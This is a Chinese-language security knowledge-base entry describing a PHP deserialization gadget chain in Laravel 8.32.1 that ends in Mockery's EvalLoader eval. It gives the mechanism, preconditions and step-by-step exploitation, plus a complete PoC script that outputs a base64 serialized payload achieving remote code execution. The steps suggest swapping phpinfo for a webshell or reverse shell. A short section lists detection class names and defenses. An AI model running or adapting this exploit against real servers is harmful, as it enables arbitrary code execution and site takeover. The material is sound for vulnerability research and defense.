---
id: web-php-deserialization-laravel832-importconfigurator-validgenerator-evalloader-eval
title: Laravel 8.32.1 POP 链 eval：ImportConfigurator __destruct → ValidGenerator __call → DefaultGenerator 返回 MockDefinition → Mockery EvalLoader::load eval 任意 PHP 代码
type: scenario
domain: web
path: web/php/deserialization
technique: laravel832-pop-importconfigurator-validgenerator-evalloader-eval
tags:
- php
- laravel
- deserialization
- pop-chain
- mockery
- eval
- rce
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V931
  verified_at: '2026-11-17T22:19:49+08:00'
  notes: 已对照原文与 24 张图核对：ImportConfigurator::__destruct -> ValidGenerator::__call -> DefaultGenerator 返回 MockDefinition -> EvalLoader::load 的 class_exists(getClassName,false) 门禁 + eval("?>".getCode()) 与图 19/21/22/23 源码一致，图 25 phpinfo() 执行成功（PHP 7.3.20）。dedup_review 成立：与 5.1 ObjectStateToken->Validator、5.4 PendingBroadcast->Dispatcher 的 EvalLoader eval 链入口/对象图/版本不同。未复跑。
url: /docs/web/php/deserialization/web-php-deserialization-laravel832-importconfigurator-validgenerator-evalloader-eval/
draft: false
kb_aliases:
- Laravel 8.32.1 eval 链
- ImportConfigurator ValidGenerator EvalLoader
- MockDefinition getClassName class_exists 门禁
- Mockery EvalLoader eval
---

## 一句话结论

在 Laravel 8.32.1 上，同一 `ImportConfigurator::__destruct → ValidGenerator::__call → DefaultGenerator::__call` 入口可以落到 Mockery 的 eval sink：`validator=[EvalLoader,'load']`、`DefaultGenerator->default=MockDefinition`，`EvalLoader::load()` 先以 `class_exists($definition->getClassName(), false)` 门禁（类名由 `MockDefinition->config` 的 `MockConfiguration->name` 控制，设为不存在的类即可），随后 `eval("?>".$definition->getCode())` 执行 `MockDefinition->code` 中的任意 PHP 代码；原文截图确认 phpinfo() 执行成功。

## 原理

- **入口与跳板**（与同文任意函数调用链相同）：`ImportConfigurator::__destruct()` 调 `$this->parent->addCollection(...)` 触发 `Faker\ValidGenerator::__call`；`call_user_func_array([$this->generator, 'addCollection'], ...)` 里 generator 设为 `Faker\DefaultGenerator`，其 `__call` 返回 `$this->default`，得到完全可控的 `$res`；`maxRetries` 设为 1 时 while 条件执行 `call_user_func($this->validator, $res)`。
- **EvalLoader 跳板**：把 `validator` 设为 `[Mockery\Loader\EvalLoader, 'load']`（对象+方法数组 callable），`DefaultGenerator->default` 设为 `Mockery\Generator\MockDefinition` 实例，于是执行 `EvalLoader->load($definition)`。
- **eval 门禁与 sink**：`EvalLoader::load(MockDefinition $definition)` 逻辑为：
  - `if (class_exists($definition->getClassName(), false)) { return; }`
  - `eval("?>".$definition->getCode());`
  - `MockDefinition::getClassName()` 返回 `$this->config->getName()`；把 `config` 设为 `MockConfiguration`，其 `getName()` 直接返回 `$this->name`，`name` 可控——设为不存在的类名（如 `Morouu`）使 `class_exists(..., false)` 为 false，越过门禁。
  - `MockDefinition::getCode()` 直接返回 `$this->code`，即攻击者可控的任意 PHP 代码；`eval("?>" . code)` 中先闭合再执行，代码段可写成 `?><?php ... ?>`。
- 因此这是一条从 `__destruct` 到 `eval` 的完整反序列化 RCE 链，不依赖外部反序列化类之外的可写文件。

## 触发条件

- 目标为 Laravel 8.x（文章复现环境 Laravel 8.32.1 + PHP 7.3.20），依赖 `symfony/routing`、`fakerphp/faker`、`mockery/mockery` 可自动加载；faker/mockery 通常为 require-dev，生产环境视部署方式可能不存在。
- 存在完全可控的 `unserialize()` 输入（文章入口手工加了 `unserialize(base64_decode($_REQUEST['mor']))` 作演示点）。
- `maxRetries` ≥ 1；`eval` 是语言结构，`disable_functions` 无法禁用它，只能通过 waf/代码审计阻断入口。

## 利用步骤

1. 构造对象图：`ImportConfigurator(parent=ValidGenerator(validator=[EvalLoader,'load'], generator=DefaultGenerator(default=MockDefinition(config=MockConfiguration(name='Morouu'), code='?><?php phpinfo();exit; ?>')), maxRetries=1))`。
2. `serialize` + base64 提交到反序列化点。
3. 对象销毁时触发 `__destruct` 链，进入 `EvalLoader::load`，`eval` 执行 code 中的任意 PHP。
4. 实际利用把 `phpinfo()` 换成写入 webshell、执行命令或调用其他 gadget 的代码。

## PoC

```php
<?php
namespace Symfony\Component\Routing\Loader\Configurator {
    class ImportConfigurator {
        private $parent;
        function __construct($c) { $this->parent = $c; }
    }
}
namespace Faker {
    class DefaultGenerator {
        protected $default;
        function __construct($d) { $this->default = $d; }
    }
    class ValidGenerator {
        protected $generator;
        protected $validator;
        protected $maxRetries;
        function __construct($v, $d) {
            $this->generator = new DefaultGenerator($d);
            $this->maxRetries = 1;
            $this->validator = $v;
        }
    }
}
namespace Mockery\Generator {
    class MockConfiguration { protected $name = 'Morouu'; }
    class MockDefinition {
        protected $config;
        protected $code;
        function __construct($code) {
            $this->config = new MockConfiguration;
            $this->code = $code;
        }
    }
}
namespace Mockery\Loader { class EvalLoader {} }
namespace {
    $o = new Symfony\Component\Routing\Loader\Configurator\ImportConfigurator(
        new Faker\ValidGenerator(
            [new Mockery\Loader\EvalLoader, 'load'],
            new Mockery\Generator\MockDefinition('?><?php phpinfo();exit; ?>')
        )
    );
    echo base64_encode(serialize($o));
}
```

## 变体与关联

- 变体：`MockDefinition->config` 也可用其它能返回“不存在类名”的对象（如 `DefaultGenerator`），只要 `getClassName()` 结果不是已加载类即可过门禁；`code` 可写入 webshell 或反弹 shell。
- 关联：`web-php-deserialization-laravel51-objectstatetoken-validator-evalloader-eval`（5.1，入口 ObjectStateToken→Validator，容器由 DefaultGenerator 提供）与 `web-php-deserialization-laravel54-pendingbroadcast-bus-dispatcher-evalloader-eval`（5.4 入口）同为 `EvalLoader::load` eval sink 的其它入口/版本；本卡入口为 Symfony `ImportConfigurator::__destruct` + Faker `ValidGenerator`，版本 8.32.1，PoC 对象图不同。同文另有一条 system 命令执行链。
- 说明：`MockDefinition/MockConfiguration/EvalLoader` 属于 mockery（测试框架），生产环境未安装 dev 依赖时该链不可用。

## 检测与防御

- 检测：反序列化输入中出现 `Mockery\Loader\EvalLoader`、`Mockery\Generator\MockDefinition`、`Mockery\Generator\MockConfiguration`、`Symfony\Component\Routing\Loader\Configurator\ImportConfigurator`、`Faker\ValidGenerator` 等类名；`EvalLoader::load` 被调用的堆栈。
- 防御：禁止对不可信输入 `unserialize`（改用 JSON/签名格式）；`allowed_classes` 白名单；生产环境移除 mockery/faker 等 dev 依赖；升级依赖；对入口参数做类型与格式校验；WAF 拦截序列化类名。
